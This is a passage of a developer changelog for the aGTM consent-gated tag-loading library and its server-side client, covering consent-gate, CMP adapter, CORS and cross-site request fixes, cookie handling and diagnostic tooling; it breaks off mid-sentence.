### Fixed — configurator 2.2.0: v1.5 options, and the CMPs that actually exist

The configurator loaded the v1.5 library but generated v1.4 configurations. It now
offers `consent_store_url`, `consent_poll_ms`, `session_salt`, `user_id`,
`consent_store_enc` (with the warning that the Client answers `501`), `transport_url`/
`_enc`/`_salt` and `allowEmptyConsentConditions`, explains the event flags `_post`/
`_noConsent`/`_noDLPush`, and drops the dead `ck*` fields.

Five ways it produced a page on which GTM never loads, all fixed:
- **"No CMP"** generated no `cmp: 'none'`, so aGTM waited for a `consent_check` forever.
- **11 of 20 offered CMPs had no loadable adapter** (nine never existed in `cmp/`,
  OneTrust and Borlabs used wrong file names). The list is now the 26 adapters in `cmp/` (all but the hand-edited
  `cc_simple_cookie_regex_check` template).
- **Consent types an adapter never reports** were offered (services for Cookiebot,
  vendors for OneTrust, purposes for CCM19) — a condition that can never be met. Step 4 now
  offers only the adapter's types; the generator warns about such a condition and about an
  empty consent table.
- **Custom CMP offered no condition at all**, and the **vendor suggestions were IAB IDs**
  while the adapters report vendor names.

Also fixed: field values of one configuration leaked into the next one edited in the same
session (with 2.2.0 that would have included `consent_store_url` and `user_id`). `test/cmp/configurator-sync.test.js` keeps list, file names and types in
  step with `cmp/`. Details in `configurator/CHANGELOG-v2_1_3.md`.

### Changed — sGTM Client: the day is part of the fingerprint hash (CNIL criterion 2)

The fingerprint uid is `F{lim}1{lim}{tenant}{lim}{hash}.{YYYYMMDD}`. The day used to
trail the value only; the hash in front of it was built from request headers alone and
stayed the same across days — a stable, visible component, which is what CNIL's
criterion 2 (a time-varying component) is about. The day is now also part of the
hashed input. The full uid rotated daily before as well, so from the day after the
publish sessions keyed on the fingerprint end exactly when they did; on the publish day
itself every cookieless visitor starts a new session once. The format and the `1`
version are unchanged; nothing in the Client depends on the digit (`isFingerprintUid`
accepts any value starting with `F`), so keeping it only spares readers of the uid
outside the Client a format change. The day is read once per uid, so hash and suffix
cannot straddle midnight.

What it achieves, and what not: the visible value no longer carries a component that is
stable across days. The day is public and there is no secret salt, so whoever holds the
raw request data (IP and headers) can still recompute the id for any day — it removes the
cross-day link through the value, not through the inputs.

What this does not change: two visitors with identical headers on the same day still
derive the same key (F-156 — use the user-ID cookie or switch the fingerprint off).

**Companion:** `serverside_fingerprint` v1.2 carries the same change (same key, value
and position), so both keep producing the same ID — provided both are configured alike: the same non-empty `client_ip` variable (the Client falls back to the remote address when its field is empty, the variable does not), `fip_limiter` = `fipLimiter`, `tenant_id` = `fipIdentifier`, `fipStart` = `F`, the same `sgtm_host`, and the Client's `debug_suffix` empty.
Update it together with the Client.

### Added — the dataLayer hook warning names the script that set the hook

With `dlOrgPush` set, the `exception` "Function dataLayer.push hooked - no longer from GTM"
said *that* `dataLayer.push` had been replaced, not *by whom*: `fct_hook` carries the
wrapper's minified source, whose names change with every build of the third party. Finding
the culprit took a live debugging session — on a real shop it was the OpenAI ads pixel
(`oaiq.min.js`), whose *automatic advanced matching* wraps `dataLayer.push` and reads every
push for e-mail addresses and phone numbers; names and addresses it collects from form
fields and page content.

- New field **`fct_hook_src`** on that event: the URL of the script that set the hook,
  without query string, fragment or userinfo (a script URL may carry IDs). A hook set by an
  inline script of the page reports `inline` — never the page path, which may carry an order
  ID or a reset token —, a `blob:` script reports `blob`, and the field is empty if the stack
  names no other script (e.g. `eval`'d code).
- How: when `dlOrgPush` is set, `sendnaus()` arms a setter trap on `dataLayer.push`
  (`aGTM.f.dlHookTrap`). GTM's own push passes through. A hook that arrives right after GTM,
  before aGTM's next event, is caught too: the trap takes GTM's push as the baseline. On
  the first foreign one the trap
  reads the setter's stack (`aGTM.f.stackSrc`), stores the URL in `aGTM.d.dlHookSrc` and
  steps aside, so a script that saved the property descriptor and restores it later gets
  GTM's push back. An accessor somebody else already put on `push` is left alone, and the
  trap never throws into the script that sets `push`.
- Deliberately vendor-neutral: no list of known hooks in the library. Naming the vendor
  behind a URL is a job for a lookup table in GTM (or, later, the Inspector, which does not
  show it yet).
- With `dlOrgPush` empty (the default) nothing changes: no trap, no event.
- Documentation: README.md described `"log"` as attaching a `dlPushFunction` flag to the
  dataLayer; it has sent the `exception` event since v1.4. Corrected.

### Fixed — consent store cross-origin (F-160), CORS echo (F-189), cross-site consent writes (F-238)

**F-160.** Tenants that run the sGTM Client behind a subdomain reverse proxy
(`rp.example.com` on `www.example.com`), which makes the consent POST cross-origin. The
library sent it as `application/json` without credentials: the browser sent an OPTIONS
preflight the Client never answers, so the POST never left; and even same-site, the user-id
cookie would not have travelled and a promote's `Set-Cookie` would have been dropped. No
consent was stored and no F→C promote happened for any such tenant. Now the consent POST
goes `withCredentials` and as `text/plain;charset=UTF-8` — a CORS simple request, no
preflight. The body is the same JSON; the Client parses it whatever the header says. This
is a new optional fifth parameter of `aGTM.f.xsend`, used by the consent store only: the
`_post` transport and the aEvents tag keep `application/json` without credentials, because
their endpoints are the integrator's choice and must not start receiving the visitor's
cookies.

**F-189.** The Client echoed any request `Origin` into `Access-Control-Allow-Origin` with
`Allow-Credentials: true`. Any site the visitor later opened could `fetch()` `/aGTM.js` with
credentials and read the per-visitor body: uid, sid, `ga4sid`, counters, the stored consent.
`setCorsHeaders()` now allows only https origins whose host is the cookie domain or one of
its subdomains, or (with *Cookie Domain* `auto`, the delivered default) shares the eTLD+1 of
the sGTM host, or is listed in the new field *Additional CORS Origins* (`cors_origins`). It
runs on `/aGTM.js` and on every `/aGTMconsent` answer — the 501 refusal and whatever status
`finishConsentPost` passes through (200, 404, 502 …), so the F-236 retry sees the real status —
but not on the cross-site 403. It always sends `Vary: Origin`.
An Origin is echoed only in its plain `https://host[:port]` form, and a cookie domain that is
itself a public suffix (`de`, `co.uk`) vouches for nobody.

CORS alone did not close F-189: a foreign page can include `/aGTM.js` as a classic
`<script src>` — no Origin, cookie included — and read `aGTM.d.session` in its own window.
A request the browser marks `Sec-Fetch-Site: cross-site` from a page (judged by its
`Referer`) outside the allow-list is now served the library **without** anything personal:
no Session API lookup, no cookie, no Sources write (which also stops a foreign page from
pushing its own `?c=` page URL and referrer into the visitor's attribution — F-239), no
bot verdict, no consent-store URL. The bot check itself still runs, so `block` cannot be
dodged with a forged `Sec-Fetch-Site` header. `same-site`/`same-origin` requests and browsers
without the header are served as before. Like the write guard below, this depends on the proxy
in front of the Client passing `Sec-Fetch-Site` through.

**F-238.** CORS only decides who may *read* a response. A foreign page could still *send*
the consent POST as a `no-cors` simple request, with the `SameSite=None` user-id cookie,
and store a consent decision in the visitor's name. The handler now refuses a request
marked `Sec-Fetch-Site: cross-site` from an origin outside the allow-list with 403, before
reading the body. Browsers without the header pass — the gap they leave is the old one.
What this does **not** stop: a server-side caller (no browser, no `Sec-Fetch-Site`) that
knows a visitor's uid can still write a consent for it, because the handler takes the uid
from the body (F-240, open). The cross-site embed fix above removes the easy way to learn
that uid.

### Fixed — sGTM Client: the template did not import ("Variable "body" already exists")

GTM runs a template's test `setup` and each scenario in one scope. Since the setup block
declared its own `let body` (2026-08-05), three consent-store scenarios that still declared
`let body` themselves made the whole import fail with `Variable "body" already exists`. The
scenarios now reuse the setup variable. Server logic is unchanged. A new guard,
`test/sgtm/tpl-test-scope.test.js`, catches such a redeclaration in any template, tracked or
not, before it reaches a container.

### Fixed — Consent Mode tag: the Microsoft branch could switch off UET's own consent enforcement

The Consent Mode tag has always had a *Fire Microsoft Consent Mode*
(`ms_consent_mode`) checkbox — off by default — that mirrors the consent state to
Microsoft UET and Microsoft Clarity. It was undocumented, and reading the live
`bat.bing.com/bat.js` turned up something the Microsoft documentation does not
spell out.

**A consent push is not free.** The first push sets `uetConfig.consent.enabled`
to `true` *before* the payload is inspected, and from then on UET's
`shouldEnforce()` returns `false`. That disables two things UET does by itself:
its consent enforcement in the EEA, the UK and Switzerland — where UET's default
is **denied**, not granted — and `preEnforce()`, which about 1.5 s after load
reads the Google Consent Mode state out of `window.google_tag_data.ics` and
subscribes to TCF.

**So `ad_storage` now decides whether anything is sent at all.** It is the only
signal UET evaluates (`ad_user_data` and `ad_personalization` do not occur in
`bat.js`), and `adStorageAllowed` is computed as `'denied' !== ad_storage`
starting from an initial `true`. A payload without `ad_storage` would therefore
turn off the machinery above *and* leave the visitor on granted — the worst of
both. When `ad_storage` is not configured, the tag sends nothing to UET, and that
is the safer branch: UET keeps its own default and its own enforcement. It
previously sent `{ad_storage: undefined}`, which switched the machinery off and
resolved to granted.

**Only `granted` and `denied` count as a state.** The signal fields accept a GTM
variable, so the value is whatever it resolved to; an empty or unexpected value
used to be forwarded and — by the same `'denied' !== …` rule — read as granted.

**The "Update after Default" baseline covers all three signals** unconditionally.
It used to be built from the signals that happened to be set, so `ad_storage`
could be missing from the very default the mode exists for. UET has no region
parameter, so `cm_regions` keeps scoping the Google default only.

**`cm_wait` is passed on** as UET's `wait_for_update` (UET caps it at 10 000 ms).
Without it UET fired hits carrying the default state during the window the
integrator asked it to wait. **Clarity is all-or-nothing** — Microsoft documents
both `consentv2` fields as required, so the call happens only when `ad_storage`
and `analytics_storage` are both configured.

Documentation: `ms_consent_mode` was not mentioned anywhere in
`README-gtm-tag-consent-mode.md`. It now has its own section, including a
deliberate *"do you actually need this checkbox?"* — on a site that already uses
the Google half of this tag, leaving it off lets UET adopt the state by itself
and keep its regional enforcement. The section also corrects two things: on the
wire the `asc` parameter carries **`G`** / **`D`** (the UET Tag Helper only
*displays* granted/denied), and `asc` is absent entirely when nothing was pushed,
which looks the same as "not implemented". Nine `___TESTS___` scenarios cover the
branch.

The aGTM Inspector additionally recognises **`c.bing.com`** as a tracker — the
Conversions API's ID Sync pixel. Microsoft requires it to run client-side and
recommends firing it at least once per session, so it appears on sites that
otherwise look purely server-side, and the pre-consent leak detector could not
see it before.

### Added — aGTM Inspector: the Diagnose tab names the empty-condition gate

The breaking change further down ("an empty consent-condition table no longer loads GTM")
produces the most confusing symptom this library has: the visitor accepts everything and
GTM still never loads. The Inspector could not say why. Its health check reported "GTM
injiziert: N/A — wartet auf Consent", which is true and useless, because the wait never
ends.

The Diagnose tab now carries a **"Consent-Bedingung"** check. It reproduces `run_cc`'s gate
instead of reading the result of it (`gtmConsent`), because the whole point is to name the
cause while the symptom is still ambiguous — and it reproduces the library's exclusions
exactly rather than approximately:

- `gtmPurposes`/`gtmServices`/`gtmVendors` all empty on a v1.5+ library → **fail**, naming
  both ways out (configure a row, or `allowEmptyConsentConditions: true`).
- The same table with `allowEmptyConsentConditions: true` → **warn**, not fail: GTM loads
  for everyone including after "deny all", which is correct only if it was intended.
- `cmp: 'none'`, and `iframeSupport` **while the page really is in an iframe** → **N/A**.
  The library excludes those two explicitly, so accusing them would be a false positive.
  `iframeSupport` alone is not the exclusion — `aGTM.d.is_iframe` is now part of the
  reader snapshot so the second half is checked rather than assumed.
- A library **without** the gate → **fail** with the *opposite* explanation: there an empty
  table is fail-**open**, so GTM loads even after "deny all". Which of the two applies is
  **probed, not derived from the version number** — see the fix below for why the number
  cannot answer it.
- Neither determinable → **warn** that says so, rather than picking one of the two opposite
  behaviours. An unserialisable `aGTM.c` (the F-56 sentinel) reads exactly like "all three
  empty", so it degrades to N/A instead of making the accusation.

Also in this tab: `aGTM.d.gtmLoaded` renders the container-less lifecycle (`'no_gtm_id'`,
added in "aGTM without a GTM container now runs its own lifecycle") as *"ohne Container
(Lifecycle lief, kein Script-Tag)"* instead of printing a literal that reads like a
container ID nobody configured.

The Inspector is off the ES5/`build.sh` path; `aGTM-Inspector.zip` was re-packed.

### Fixed — aGTM Inspector: the consent-gate check asked the version number, and got the answer backwards

The "Consent-Bedingung" check decided between its two opposite verdicts — *"fail-closed:
GTM lädt nie"* vs. *"fail-**open**: GTM lädt für jeden, auch nach ‚Alle ablehnen'"* — by
comparing `aGTM.d.version` against 1.5. **The number does not carry that distinction.**
`aGTM.js` has reported `@version 1.5` since 2026-04-16; the fail-closed gate only landed on
2026-08-13. For four months a shipped build calls itself "1.5" and behaves the opposite way,
and v1.5 is still untagged while dev builds run live. For every such build the panel printed
*"GTM lädt nie"* while GTM in fact **loads after a rejection** — the one direction that
matters, reported as its opposite. `buildReportMarkdown()` copies the check's text verbatim,
so the inverted sentence travelled into the shareable compliance report as well.

It now **probes the library instead of asking its version**: `aGTM.f.config()` assigns
`allowEmptyConsentConditions` through `aGTM.f.an()`, which always writes the property, so the
key is present in `aGTM.c` from the fix onward and never before it. The check is tri-state —
key present → gated; key absent **and** the `m1` config milestone logged → not gated; neither
→ "not determinable", instead of guessing. It no longer consults the version number at all;
the number is still shown, as context rather than as evidence.

The general lesson, worth more than the fix: *a check is not measured by whether it runs, but
by whether its result answers the question.* Where a number and a probe disagree, the probe
wins. (Found by applying that rule to our own tooling after it surfaced in an external
review.)

### Fixed — CMP OneTrust/CookiePro: GTM loaded while the banner was still open

Measured on a live site: the banner was visible, `OneTrust.IsAlertBoxClosed()` was
`false`, `OptanonAlertBoxClosed` was unset — the visitor had answered nothing. aGTM
nevertheless reported a consent response, injected GTM, and a GA4 `page_view` went out
with `gcs=G100`.

The adapter opened its interaction gate on
`ConsentModel == 'opt-in' && customPayload.Interaction > 0`. **That value is not a count
of user interactions:** it was `1` on that page, while `dsDataElements.InteractionType`
— the other signal — was empty. So the gate opened before any decision existed, and
everything downstream then reported the *current* category state. Before a decision that
state is "only the non-selectable categories", which is byte-for-byte what a deliberate
*deny all* looks like.

`IsAlertBoxClosed()` is OneTrust's own answer to exactly this question and is now
authoritative on the `update` path **in both directions**: `false` makes the adapter
return `false`, so aGTM keeps waiting instead of deciding. On `init` it decides only
until something has set `hasResponse` — that short-circuit still wins, deliberately,
because the sGTM Client's `preset_with_consent` path hands in a stored earlier decision
on purpose (the auto-denial sentinel is not such a decision: run_cc resets it before the adapter runs, F-249).

**What that function actually answers**, read out of the shipped SDK (5.11.0, 6.36.0,
202608.1.0) rather than assumed: the `OptanonAlertBoxClosed` cookie is present **and** no
re-consent is due. So it means *an answer has been recorded*, not *the banner is on
screen*. It is read from `OneTrust`, else from `Optanon`. Those two are the **same
object** on every build checked (`window.OneTrust = window.Optanon = …`, confirmed live:
`OneTrust === Optanon`), and `IsAlertBoxClosed` is created in the same object literal as
`GetDomainData` — so an installation that reaches this code has it. The second lookup and
the legacy fallback are insurance against unknown or older builds, **not** a known
CookiePro trait; do not read them as "some setups keep the old behaviour", because on
those builds the fallback is unreachable. Only a real boolean counts as an answer, and a
throwing SDK method cannot escape the check.

**A region without a banner (resolved later in this release, F-198).** OneTrust can be
configured to show no banner at all in a region (`ShowAlertNotice: false`, a geolocation
rule). Where that happens and the setup is not soft opt-in, nothing writes that cookie,
so `IsAlertBoxClosed()` stayed `false` for the whole visit and GTM never loaded for those
visitors. The adapter (v1.3) now treats "OneTrust shows this visitor no banner" as the
final answer and reports the configured category state — see the upgrade notes above
and `cmp/README-cmp.md`.

Note what this does **not** change: with the condition table naming the non-selectable
category, GTM still loads after a rejection. That is a legitimate setup — "load
regardless of the choice, but only once a choice exists" — and is now described as such
in the field help (see below). The fix is about *when*, not *whether*.

Compatible with aGTM **1.4.x and 1.5.x**: the file touches only `aGTM.d.consent` and the
`typeof`-guarded `aGTM.f.log`, both unchanged across the two lines. A test asserts that
surface so a future edit cannot quietly add a 1.5-only dependency. The behavioural half
was verified by hand against the 1.4 line: the adapter now returns `false` on `update`,
and 1.4's `run_cc` has neither the field reset nor the snapshot/restore, so a `false`
there simply logs and returns.

**This reaches nobody until it is deployed.** Standalone integrations need the rebuilt
`cmp/cc_onetrust_cookiepro.min.js`; sGTM Client users need the Client template re-imported
(or the embedded code in *Your Code for CMP Check* replaced). Until then every affected
site runs unchanged.

### Fixed — CMP Tramino: a granted consent was reported as "no answer yet"

Found by the critic round on the OneTrust fix. `cmp/cc_tramino.js` set
`hasResponse = true` on its success path and then fell off the end of the function,
returning `undefined`. `run_cc()` reads that as falsy, logs `m8` and never calls
`inject()`. On the `init` path it healed itself on the next 500 ms poll through the
`hasResponse` short-circuit — so it only ever looked like a small delay. On `update`
under 1.5 the field reset clears `hasResponse` first, the short-circuit no longer
applies, and **every consent change was swallowed silently**. Now returns `true`, with a
test file that had not existed.

### Added — `PRIVACY-DATAFLOW.md`: what is sent, to whom, when, and what the default is

New document at the repository root. `README-for-Integrators.md` is a data *contract* —
which field holds what. It cannot answer the question a data protection officer actually
asks: which request leaves the browser or the server, what does it carry, who receives it,
which setting causes it, what is shipped to someone who configures nothing, and does it
happen **before or after** the consent decision. Answering that once took hours of reading
the source, and that DPO will not be the last one.

Fifteen flows, each with trigger, payload, recipient, governing field, delivered default and
consent timing: the `/aGTM.js` request with its Base64 page URL and referrer, the bot check,
the Session API read, the Sources POST, the user-id cookie, what the response body publishes
into `aGTM.d.*`, pre-init code, promote and consent write — plus the browser-side ones that
exist without the sGTM Client at all: the GTM container load, the CMP adapter file, `_post`
transport, the consent store, and the one CMP adapter that probes its vendor's CDN before
any decision has been made.

It is deliberately more than a list. It separates the two deployment shapes, because most
wrong privacy statements about aGTM come from applying shape B's flows to a standalone
install (or the reverse); it names the identifiers and says plainly that the server-side
fingerprint is **not** per-person; it carries the console snippets and the rejection test to
verify all of it on a live site rather than trusting the document; and it maps the rows onto
the fields of a GDPR Art. 30 record, so it doubles as the template an integrator fills in.

### Fixed — two rows of the same type in the consent table no longer overwrite each other

sGTM Client. *Consent Check Conditions* is a per-row table with an **Add Consent Check**
button, so requiring two services reads like two rows. The config builder assigned each row
in turn (`c[type] = value`), which means the **last** row won and the first requirement
disappeared — while the GTM UI kept displaying both. The operator saw a stricter gate than
the one that ran, and the error direction was **fail-open**: the visitor only had to grant
one of the two services. The same applied to the legacy `ck` table.

Two halves, because either alone leaves a hole:

- **Runtime:** values of the same type are joined with a comma instead of replacing each
  other. That is exactly the form `aGTM.f.chelp()` splits and ANDs, i.e. the string an
  operator would have typed into a single row. **An existing configuration with such a pair
  now enforces both values** — the gate it always looked like. If GTM stops loading for a
  container after this update, that second row was the requirement nobody was meeting.
- **UI:** the *Type* column is `isUnique` now, so the ambiguity cannot be created in the
  first place. It cannot replace the runtime fix: the column accepts a **variable**, so two
  rows can still resolve to the same type at request time without the UI ever seeing it —
  and it never sees a configuration that already exists. *(What `isUnique` does to a stored
  configuration that already contains a duplicate is untested against the GTM UI — merge such
  rows before re-importing and the question does not arise. Stated as the open assumption it
  is, rather than as a fact.)*

That last point is why the merge is **logged**, one `warn` line per affected type, carrying
the resulting value:

```
✗ Consent condition type listed more than once - the values are combined with AND,
  which is STRICTER than before v1.5. Merge them into a single comma-separated row:
  gtmServices = ga4,meta
```

Nobody should have to read a changelog to find out why GTM stopped loading after an update.
The line sits in the container log, i.e. where the symptom is, and it disappears when the
rows are merged into one. A duplicate that merely repeats a value already required changes
nothing and is *not* reported as a tightening.

**Values are normalised, not concatenated** — every token trimmed, blanks and repetitions
dropped. That is what makes the merge safe rather than dangerous: a raw join would have
turned a single typed trailing comma (`ga4,` plus `meta`) into `ga4,,meta`, and the consent
check at that time required an **empty** token, which no consent string contains (since the
`,x,` fix further up, the library skips empty entries itself; the normalisation stays). The gate would have
been shut for 100% of visitors on a site where that same configuration worked before — a
total measurement outage caused by the fix itself, on the next template re-import. A
blank-only cell (`"   "`) was the same failure without needing the comma.

Rows that carry no requirement are refused rather than written, each with its own `warn` line:
a type outside the six known keys, a value that is not a string, and a row that adds nothing.

**The type is whitelisted by value, not just checked for shape** — the same doctrine as the
bot check, and for a concrete reason. Because the column takes a variable, a type resolving to
`allowEmptyConsentConditions` used to write a non-empty string into it, which the library
reads as truthy: the whole fail-closed gate above would switch back **off**, and the checkbox
that owns that key only overwrites the value when it is ticked — so it survived in exactly the
default configuration. `cmp` → `'none'` and `gtm` (corrupting the container table into a
string) were reachable the same way. The lookup uses `=== 1`, so `constructor`/`toString`
cannot inherit their way through.

One table further up, the **container table** has the same defect and is now at least
reported: two rows with the same GTM id collapse into one, the earlier row's settings vanish
silently, and if the surviving row is the one *without* a consent check, the container loads
before any decision. Which row should win is a product decision, so this one is logged, not
repaired.

### Fixed — the user-id cookie default is `_tpf`, the name that was actually in use

For part of the v1.5 development the default was `_TPU`, and it was never a chosen name:
it was the **example** in the field help of the older, separate *user_id* server template,
whose field had no default at all (*"If this field is left empty, no cookie will be
created"*). The Session refactor (`9d302d7`) promoted that example to the default of the
new `cookie_name` field. Nobody noticed for one simple reason — **every real installation
had this field set to `_tpf` by hand**, and no customer site carries a `_TPU` cookie at
all. The default now matches what actually runs.

That also settles a question the repository could not answer before: `_TPU` had no origin
in any comment or commit message, which is exactly why it was worth chasing. `_tpf` has no
recorded meaning either — not even its author remembers — but it is the name in the field,
and matching reality beats renaming it to something that reads better.

**The correction is still non-destructive.** A default that only moves would orphan any
cookie written under the old name: the visitor looks brand new, loses their stable `C.*`
id and the consent recorded under it, and gets asked by the CMP again. So the Client still
**reads** `_TPU`, carries the value over to the current name, and then retires the old
cookie. `_TPU` is never written again. Both the `/aGTM.js` path and the `/aGTMconsent` POST
handler read through the same helper — missing the POST path would have minted a fresh uid
for exactly those visitors.

The fallback is not cosmetic in one specific way: the cleanup that removes an `F.*`
fingerprint wrongly written into the cookie (fixed earlier in this release) searches under
the *configured* name. Without the legacy read it would never find those again, and they
would sit in browsers for their full lifetime — the one outcome that cleanup exists to
prevent.

An explicitly configured *Cookie Name* always wins; only the default moved.

### Breaking — an empty consent-condition table no longer loads GTM

**If GTM stops loading after this update, this is why, and the fix is one row in a
table.** `aGTM.f.chelp()` answers "nothing required → satisfied", so with `gtmPurposes`,
`gtmServices` and `gtmVendors` all empty the condition chain was `true` for everybody —
including a visitor who had just clicked *deny all*. That was not a corner case: the sGTM
Client ships its *Consent Check Conditions* table **empty**, so it was the delivered
default (F-167). An empty requirement is now treated as "nothing has been expressed that
could justify loading", i.e. fail-closed.

Who is affected: anyone running a CMP with no condition configured. Nothing else changes —
a configured requirement behaves exactly as before, in both directions (a met requirement
grants, an unmet one denies, F-49 unchanged). `cmp: 'none'` and the iframe mode set the
flag directly and never pass through this chain; they are explicit choices, whereas an
empty table is a blank, and the two must not be confused.

**The opt-out:** `allowEmptyConsentConditions: true` (sGTM Client: *Load GTM without any
consent gate*) restores the old behaviour for the empty case. It cannot weaken a
requirement you did configure — with at least one of the three set it has no effect at all,
by design: it is an opt-out for the blank form, not a global "load GTM anyway" switch.

When the gate closes for this reason, aGTM writes **one** log entry
(`m_consent_no_conditions`) — once, not per call, because `run_cc('update')` also runs on
the consent poll and an entry per tick would bury the log it is meant to explain. Read it
with `aGTM_debug.js` or the aGTM Inspector.

Two existing tests had to be rewritten for this, and that is worth stating plainly: both
asserted `gtmConsent === true` for a configuration with **no requirement at all**. They
were not wrong about the code — they documented the fail-open faithfully. They now state a
real requirement, which is what they meant to test.

### Added — aGTM without a GTM container now runs its own lifecycle

An instance with no container configured emitted **nothing**: no `aGTM_ready` (and with it
no `hastyEvents` for the DL-Repeat tag), no `aPageview`, no `aGTM_consent`. The dataLayer
simply stayed empty, without an error. The pushes live inside `aGTM.f.gtm_load`, which was
only ever called per configured container. The v1.2 changelog already promised this ("load
aGTM without loading a container"); the branch written for it accessed the loop variable of
a loop that never ran, threw a `TypeError`, and thereby killed `init()` outright — that was
F-175, removed rather than repaired because reviving it needed decisions a bugfix must not
make silently. This is that decision (F-177).

The case it serves: **GTM is loaded by someone else** — the CMS, another script, a
hand-placed snippet — while the page still needs aGTM's events. GTM replays the dataLayer
array from its start, so it picks them up even when it loads after aGTM.

- `gtm.js` is deliberately **not** emitted without a container. That event announces a GTM
  load; aGTM performs none here, and an externally loaded GTM emits its own.
- The `gtmLoaded` bookkeeping moved **in front of** the no-container exit. It gates the
  lifecycle block ("did we already announce ourselves?"), and behind that exit it never ran
  without a container — every further call would have re-fired `aGTM_ready`. The
  `'no_gtm_id'` placeholder was written for exactly this case and had been unreachable
  since it was introduced.
- Only on the post-consent `initGTM(false)` pass, never on the pre-consent `initGTM(true)`
  one for `noConsent` containers — announcing readiness before the decision would be wrong.
- **No new switch.** Configuring no container is already the integrator saying "aGTM does
  not load GTM here"; a second flag repeating it would only be one more thing to know.

### Fixed — a visitor could inherit a stranger's consent through the fingerprint

Without a user-ID cookie the sGTM Client keys the session on a server-side fingerprint
derived from IP, user agent, client hints and ASN/geo. That is **not per-visitor**: two
people behind the same NAT on the same browser build derive the same key. The Client then
passed the stored consent of whoever got there first into `cfg.session.consent`, the
library set `preset_with_consent`, and GTM was injected for someone who had never seen a
CMP (F-156).

A stored decision is now only passed through for a **cookie-bound** uid. An `F.*` cookie
still counts — it sits in that one browser, and the lazy F→C promote needs the consent — so
the migration path is unaffected; what is excluded is the case where the uid came from the
fingerprint because no cookie exists. Such a visitor gets **no preset**, and the CMP decides.

The server-side auto-denial stays for a returning visitor with **nothing on file**, with or
without a cookie — **but only where the library can later replace it with the CMP's own
answer** (F-251, see the Upgrading list). It cannot grant — its services are the sentinel `,aGTMconsent,`, so
no tag that requires a CMP consent fires; GTM itself loads, and so does any tag without a consent condition (`auto_deny_load_gtm`, default on). It deliberately does **not** stand
in for a withheld decision: for a visitor who clicked "deny all" it would load GTM where
their own denial does not, and for one who agreed it would mask the grant at init, because
`consent_check('init')` returned early once `hasResponse` was set (since F-249 the library asks
the CMP first on the auto-denial, but only for ~1.5 s, so a withheld decision still gets no preset). A cookieless first-time
visitor whose fingerprint session already counted a request (someone else behind the same
NAT, within the Session API's 30-minute window) counts as returning and can get the
auto-denial on the first page.

**What remains open:** consent is still *persisted* under the shared fingerprint key when
no cookie exists, so the shared record can still be written. Closing that is a separate
step, deliberately not bundled here.

### Fixed — sGTM Client: a withdrawal on record did not reach the user-id cookie on `/aGTM.js`

With *Cookie Mode: Consent Required*, the `/aGTM.js` path treated the cookie's mere
presence as the consent. Its delete branch asked for "cookie present **and** not allowed"
and could never fire, and the cookie was refreshed on every request — even for a visitor
whose withdrawal the Session API had on record (F-154).

Only the `/aGTMconsent` POST writes a decision into that record, and it deletes the cookie
itself. The GET path now covers what the POST cannot: *Delete Cookie if Consent is denied*
switched on after the withdrawal, a changed consent requirement, a POST whose `Set-Cookie`
never reached the browser (plausibly an aborted navigation — not observed), or another
writer to the Session API. (A
cross-origin consent POST did not arrive at all — F-160, fixed further up.)

It deletes (under every name the Client reads, like the POST handler) only on **positive
evidence**: an authoritative answer carrying a real CMP decision — not the auto-denial
block, with an explicit services/purposes/vendors signal — that does not grant the required
consent. That is stricter than the POST handler, which deletes on any non-grant. No record,
a Session API outage, the Client's own auto-denial, a decision without any signal, and
every tenant without a configured consent requirement leave the cookie alone. With a
withdrawal on record the cookie is no longer refreshed either, even with the delete
checkbox off. Cookie modes *Always* and *Never* are unaffected.

**Know this before changing the consent requirement:** the requirement is re-checked
against the recorded consent on every request, so a new or mistyped requirement deletes
the cookies of every returning visitor whose record does not meet it. Each such delete is
logged as a `warn` line (requirement and recorded strings, no uid — though a request log
can still tie it to a visitor), because in healthy operation the POST handler has already
done the delete and this path stays quiet. Two limits: with the delete checkbox **off**, the
same change stops the refresh for those visitors **without** a log line, so their cookies
run out silently; and a cookie the delete cannot reach (another domain, or another path that
still covers the `/aGTM.js` request, e.g. after a `cookie_domain` change) repeats the `warn`
on every request while the withdrawal stays on record, until it expires.

`test/sgtm/cookie-withdrawal.test.js` pins both sides. Five guards are caught by mutation;
three further terms (`sessionRead.ok`, `hasResponse`, the cookie itself) are implied by the
pass-through filter and kept as defence in depth, so no test can distinguish them.

### Fixed — a consent requirement written as `,x,` blocked GTM for everybody

`aGTM.f.chelp()` split a requirement on commas and checked every piece, including the
empty ones. A requirement typed in the same form as a consent string —
`gtmPurposes: ',analytics_storage,'` — therefore also demanded `,,`, which no consent
string contains: GTM never loaded, for any visitor, and nothing in `aGTM.l` said why
(seen live with a pre-1.5 sGTM Client, which passes the consent table through verbatim, while the CMP had reported `analytics_storage` granted).
Empty pieces are now skipped. A requirement made of separators only (`','`) stays
**closed** — it is a misconfiguration, not "nothing required". The sGTM Client already
normalised its consent table; that normalisation stays as defence in depth and for its
"adds nothing" report. Library releases before this fix keep the old behaviour: write the
requirement without the surrounding commas there. ⚠️ On **1.4.x** that alone is not enough:
those releases also treat an **empty** consent string as "no data" and let any requirement
pass (fixed in 1.5 as the fail-closed consent check above), so a consent check that reports
"declined" as an empty string loads GTM after *reject all* once the commas are gone. Update to
1.5, or have the consent check report a declined state as a non-empty value that matches no
requirement.

### Fixed — a consent decision the Session API refused was lost without a trace

Measured in production over 7 days: about 2.8 % of the consent writes behind
`POST /aGTMconsent` were answered `404 "no active session"`. The sGTM Client ignored the
status — it logged nothing outside debug mode and answered the browser `200 {ok:true}`
regardless. That also switched off the library's own retry: it keeps `consent_hash` on a
non-2xx and tries again, but it never saw one, set `session_status = 'synced'` and stopped.
The server-side copy of the decision was missing until the visitor's next page view.

- **Client:** a `404` from the consent write means there is no active session under that uid —
  typically the session window ran out between page load and decision (a banner or tab left
  open), but also a session pointer or object that expired altogether. For a cookie-bound `C.*` uid the Client now
  reads the session with the same `GET` the `/aGTM.js` path uses and writes **exactly once**
  more. As stated by the api4sgtm maintainer: the consent write answers `404` when the session
  pointer or object is missing or 30 minutes have passed since the last session read (the write
  itself does not extend the session), and a read outside that
  window starts a new session with `counter` 0 — so the rewrite lands. A fingerprint `F.*` uid is not healed: it is a shared key (F-156). Any status that is
  still not 2xx is logged at `warn` (stage and status, no uid) and passed on to the browser;
  a transport error becomes `502`. The response body's `ok` follows the status.
- **Library:** passing the status on re-enabled a retry that had no limit — the 2 s consent
  poll would have re-POSTed on every tick for as long as the server refused, about 1800
  requests an hour from one open tab. The retry is now capped at **3 POSTs per consent
  state**, none for the same state while one is in flight (`aGTM.d.consent_store_try`); a
  new decision starts a fresh budget. Giving up is logged once (`e_consent_store_gave_up`),
